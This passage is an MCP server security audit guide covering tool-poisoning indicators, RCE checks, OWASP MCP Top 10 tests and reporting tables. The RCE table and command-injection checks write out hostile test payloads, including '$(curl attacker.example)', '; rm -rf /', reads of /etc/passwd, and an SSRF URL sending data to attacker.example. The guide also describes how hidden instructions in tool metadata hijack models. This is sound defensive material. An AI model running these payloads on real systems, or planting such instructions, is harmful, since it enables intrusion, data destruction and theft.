  4. **Hidden or zero-width characters.** Zero-width spaces and bidirectional control characters (`U+200B` to `U+200F`, `U+202A` to `U+202E`, `U+2060`, `U+FEFF`).
  5. **Comment-smuggled instructions.** Directives hidden inside HTML or Markdown comments (`<!-- ... -->`).
- Treat static indicator matches as triage signals rather than mechanical failures:
  - Mark **FAIL** at **Critical** when indicator 4 (hidden or zero-width characters) or indicator 5 (comment-smuggled instructions) appears. Also mark **FAIL** at **Critical** when you confirm that a match on indicators 1 through 3 works against the user, such as overriding instructions, hiding actions from the user, reading credential paths, or sending data where the tool's purpose does not need it.
  - Mark **NEEDS INVESTIGATION** and quote the exact text when an indicator match is ambiguous and requires human judgment.
  - Mark **PASS** when a phrasing is a benign usage or routing hint aligned with the tool's stated purpose, such as telling the model to call `list_notes` before answering questions about notes, or describing a messaging tool that sends messages to a channel.
- In client or host code, treat tool annotations as untrusted unless they come from trusted servers (**MUST**).
- Servers **SHOULD** return `tools/list` in a deterministic order (PR #2516). Under this guide's rule, client hash-pinning checks canonicalize tool definitions rather than relying on list order alone.

**What to check**

- Inspect all tool registrations, decorator docstrings, JSON Schema descriptions, and dynamically assembled metadata for the five indicators above. Distinguish adversarial instructions from benign tool-usage hints.
- Confirm that tool metadata is static and server-controlled rather than interpolated from untrusted external sources.
- In client or host code, verify that tool annotations do not drive authorization decisions for untrusted servers.

**Key pitfall.** Hidden instructions in docstrings or parameter descriptions hijack model behavior before any tool code executes.

## RCE checks

| RCE class | Dangerous code | Safe alternative | Test payload | CWE |
|---|---|---|---|---|
| Command injection | `exec("convert " + args.filename)`, `os.system(f"process {user_input}")`, `Process.Start("cmd", "/c " + toolArg)` | `execFile("convert", [args.filename])`, `subprocess.run(["process", user_input], shell=False)` | `; rm -rf /`, `$(curl attacker.example)`, `| net user` must be rejected or treated literally | CWE-78 |
| Dynamic code evaluation | `eval(args.expression)`, `exec(tool_output)`, `new Function(args.code)()` | Sandboxed parser, AST-based evaluation, or predefined allowlist | `__import__('os').system('whoami')`, `require('child_process').exec('id')` must be rejected | CWE-94, CWE-95 |
| Unsafe deserialization | `pickle.loads(user_data)`, `yaml.load(input, Loader=yaml.UnsafeLoader)`, `BinaryFormatter.Deserialize(stream)` | `yaml.safe_load()`, `JSON.parse()` plus schema validation. Avoid binary formats for untrusted input. | Crafted serialized payloads must be rejected or safely handled | CWE-502 |
| Path traversal | `fs.readFile(args.path)` without validation, `open(user_path, 'w')` | Canonicalize and enforce an allowlisted base directory before read, write, or execute | `../../../../etc/passwd`, `C:\Windows\System32\config\SAM`, `..\..\..\.env` must be rejected | CWE-22 |
| SSTI | `Template(user_input).render()`, `Handlebars.compile(args.template)({data})` | Never use user input as template source. Use predefined templates with parameters only. | `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` must not render `49` | CWE-1336 |
| Dependency hijacking | Unpinned dependencies such as `"lodash": "^4.0.0"`, or internal package names resolvable from public registries | Pin exact versions, keep lock files with integrity hashes, use trusted scoped registries, and verify signatures where available | Run `npm audit`, `pip audit`, or `dotnet list package --vulnerable`, and review for CVEs and suspicious packages | CWE-829 |
| SSRF | `requests.get(user_param)`, `fetch(user_input)`, `HttpClient.GetAsync(user_input)` | Allowlist schemes and domains, block RFC 1918 and link-local targets, and validate URLs before sending | `http://169.254.169.254/latest/meta-data/`, `http://localhost:8080/admin`, `http://attacker.example/?data=stolen` must be rejected | CWE-918 |

## OWASP MCP Top 10

Evaluate against the OWASP MCP Top 10, 2025 edition.

### MCP01:2025. Token Mismanagement and Secret Exposure

- **Test.** Search for hardcoded secrets, token logging, and form-mode elicitation collecting secrets (**MCP-09**). Verify that secrets come from environment variables or a secrets manager, tokens are short-lived and rotated, and the server blocks token passthrough (**MCP-01**).
- **Pass.** No hardcoded secrets, redacted sensitive fields, no secrets in form-mode elicitation, short-lived tokens, and no token passthrough.
- **Fail.** Hardcoded secrets, token logging, form-mode secret collection, or long-lived unrotated tokens.

### MCP02:2025. Privilege Escalation via Scope Creep

- **Test.** Review scopes and roles. Confirm least privilege and per-request authorization, reject unjustified wildcard admin scopes, and check for runtime capability expansion.
- **Pass.** Least-privilege scopes, per-request authorization, and no runtime capability expansion.
- **Fail.** Broad scopes, one-time authentication only, or self-escalating tools.

### MCP03:2025. Tool Poisoning

- **Test.** Check whether tool definitions are static and server-controlled. Scan for all five static tool-poisoning indicators (**MCP-12**), check whether tools can alter metadata, and check whether outputs contain model-directed instructions.
- **Pass.** Static server-controlled definitions, no confirmed poisoning indicators, and data-only outputs.
- **Fail.** A confirmed poisoning indicator, external metadata sources, or outputs with embedded instructions. Mark an unconfirmed indicator match as **NEEDS INVESTIGATION**.

### MCP04:2025. Software Supply Chain Attacks and Dependency Tampering

- **Test.** Check for lock files, exact version pinning, suspicious `postinstall` scripts, dependency audit results, signed components or provenance checks where applicable, and trusted registries.
- **Pass.** Pinned dependencies, a committed lock file, no known vulnerabilities, and no suspicious post-install scripts.
- **Fail.** Unpinned dependencies, no lock file, unpatched CVEs, or untrusted registries.

### MCP05:2025. Command Injection and Execution

- **Test.** Search for shell execution APIs and string-built commands. Trace whether tool input reaches shell execution, and test `; ls`, `$(whoami)`, and `| cat /etc/passwd`.
- **Pass.** No shell execution from untrusted input, or only parameterized allowlisted execution.
- **Fail.** User input reaches shell commands, `shell=True` with formatted strings, or unsafe concatenation.

### MCP06:2025. Intent Flow Subversion

- **Test.** Check whether tool output returns to the model, whether external content is sanitized, truncated, or tagged as untrusted data, and whether chained tool calls and MRTR flows have guardrails. Test adversarial instruction-bearing output.
- **Pass.** Tool outputs are data, untrusted content is sanitized or sandboxed, and chaining has guardrails.
- **Fail.** Raw external content returns to the model with no chaining limits.

### MCP07:2025. Insufficient Authentication and Authorization

- **Test.** Send requests without authentication and with expired or invalid tokens. Verify per-tool authorization, `aud` validation, header-body consistency (**MCP-06**), and task authorization (**MCP-10**). Confirm that authentication runs in the server, not only at a gateway.
- **Pass.** All endpoints require valid authentication, per-tool authorization exists, and enforcement runs server-side.
- **Fail.** Any unauthenticated access, missing per-tool authorization, or gateway-only enforcement.

### MCP08:2025. Lack of Audit and Telemetry

- **Test.** Invoke a tool and confirm logs capture caller identity, tool name, timestamp, and W3C trace context (`traceparent`, `tracestate`, `baggage` in `_meta` per SEP-414 when present). Trigger an error and confirm useful context, and verify centralized logging and alerting.
- **Pass.** Tool invocations are logged with caller identity, logs are centralized, and alerts exist.
- **Fail.** Missing logs, no caller identity, local-only logging, or no alerting.

### MCP09:2025. Shadow MCP Servers

- **Test.** Verify that the server exists in service inventory. Inspect for undocumented MCP endpoints or exposed non-standard ports, check development and staging isolation, and verify an owner and review trail.
- **Pass.** All servers are inventoried, isolated appropriately, and owned.
- **Fail.** Undocumented servers, development or test exposure into production networks, or no ownership.

### MCP10:2025. Context Injection and Over-Sharing

- **Test.** Inspect tool responses for data minimization and check for PII or full objects when only subsets are needed. Verify state-handle principal isolation (**MCP-02**) and `cacheScope: "private"` on user-scoped cacheable results (**MCP-07**).
- **Pass.** Minimal data is returned, sensitive fields are masked or excluded, and context and caches are isolated per principal.
- **Fail.** Full objects are returned unnecessarily, PII is exposed, or state or caches are shared across users.

## Compliance output format

In every summary table below, the **Justification** cell must cite specific file and line evidence for the status.

### Protocol and transport

| Check | Status | Severity | Justification |
|---|---|---|---|
| Target type | Server, Client, or Gateway | - | ... |
| Target revisions | 2026-07-28, 2025-11-25 or earlier, Mixed, or Unknown | - | ... |
| Transport and exposure | Network-exposed HTTP, Localhost HTTP, or Local stdio | - | ... |
| HTTP plus Server-Sent Events | PASS, FAIL, or N/A | Medium on FAIL | ... |
| Older protocol revision | PASS, FAIL, or N/A | Low on FAIL | ... |
| `server/discover` | PASS, FAIL, NEEDS INVESTIGATION, or N/A | Medium on FAIL | ... |
| Unsupported version handling (HTTP 400 and `-32022`) | PASS, FAIL, NEEDS INVESTIGATION, or N/A | Medium on FAIL | ... |
| State model | Stateless, State handles, or Legacy `Mcp-Session-Id` | - | ... |

### Control summary

| Control | Name | Status | Severity | Justification |
|---|---|---|---|---|
| MCP-01 | Auth and identity isolation | PASS, FAIL, NEEDS INVESTIGATION, or N/A | Critical, High, Medium, Low, or - | ... |
| MCP-02 | State handles (and legacy sessions) | ... | ... | ... |
| MCP-03 | Rate limiting and abuse protection | ... | ... | ... |
| MCP-04 | Input schema validation | ... | ... | ... |
| MCP-05 | Production SDK usage | ... | ... | ... |
| MCP-06 | Request header and body consistency | ... | ... | ... |
| MCP-07 | Cache scope on cacheable results | ... | ... | ... |
| MCP-08 | Client issuer validation and credential binding | ... | ... | ... |
| MCP-09 | Elicitation secret isolation and MRTR state integrity | ... | ... | ... |
| MCP-10 | Task handle entropy and per-request authorization | ... | ... | ... |
| MCP-11 | JSON Schema `$ref` and composition bounds | ... | ... | ... |
| MCP-12 | Static tool-poisoning indicators | ... | ... | ... |

Apply these scoring rules across the summary tables:

- Use **PASS** only when the code clearly satisfies the control.
- Use **FAIL** when the violation is observable.
- Use **NEEDS INVESTIGATION** when compliance depends on deployment configuration, identity-provider state, SDK internals, logs, or other evidence not visible in source.
- Score a **MUST** or **MUST NOT** violation at the control's stated severity.
- Score a **SHOULD** gap one severity level lower unless the control explicitly names it a guide requirement, such as CSPRNG handles and principal binding in **MCP-02**.
- Put `-` in the **Severity** column for **PASS** and **N/A**.

### RCE summary

| RCE class | Status | Severity | Justification |
|---|---|---|---|
| Command injection | SAFE, AT RISK, or N/A | Critical, High, Medium, Low, or - | ... |
| Dynamic code evaluation | ... | ... | ... |
| Unsafe deserialization | ... | ... | ... |
| Path traversal | ... | ... | ... |
| SSTI | ... | ... | ... |
| Dependency hijacking | ... | ... | ... |
| SSRF | ... | ... | ... |

### OWASP summary

| Risk | Status | Justification |
|---|---|---|
| MCP01:2025 | PASS, FAIL, NEEDS INVESTIGATION, or N/A | ... |
| MCP02:2025 | ... | ... |
| MCP03:2025 | ... | ... |
| MCP04:2025 | ... | ... |
| MCP05:2025 | ... | ... |
| MCP06:2025 | ... | ... |
| MCP07:2025 | ... | ... |
| MCP08:2025 | ... | ... |
| MCP09:2025 | ... | ... |
| MCP10:2025 | ... | ... |

### Manual follow-ups

List every check you could not resolve from source code, and name the artifact or access required to verify it.

## Exception process

When a repository cannot meet a control before release, follow this exception process:

- **Document the gap.** Identify the unmet control, the exact deviation, residual risk, and any compensating controls.
- **Get explicit approval.** Route the exception through security and release approval with an owner and an expiration or review date.
- **Track and re-evaluate.** Record the approved exception with compliance results and revisit it on expiry or whenever the server, tools, traffic profile, or exposure changes.
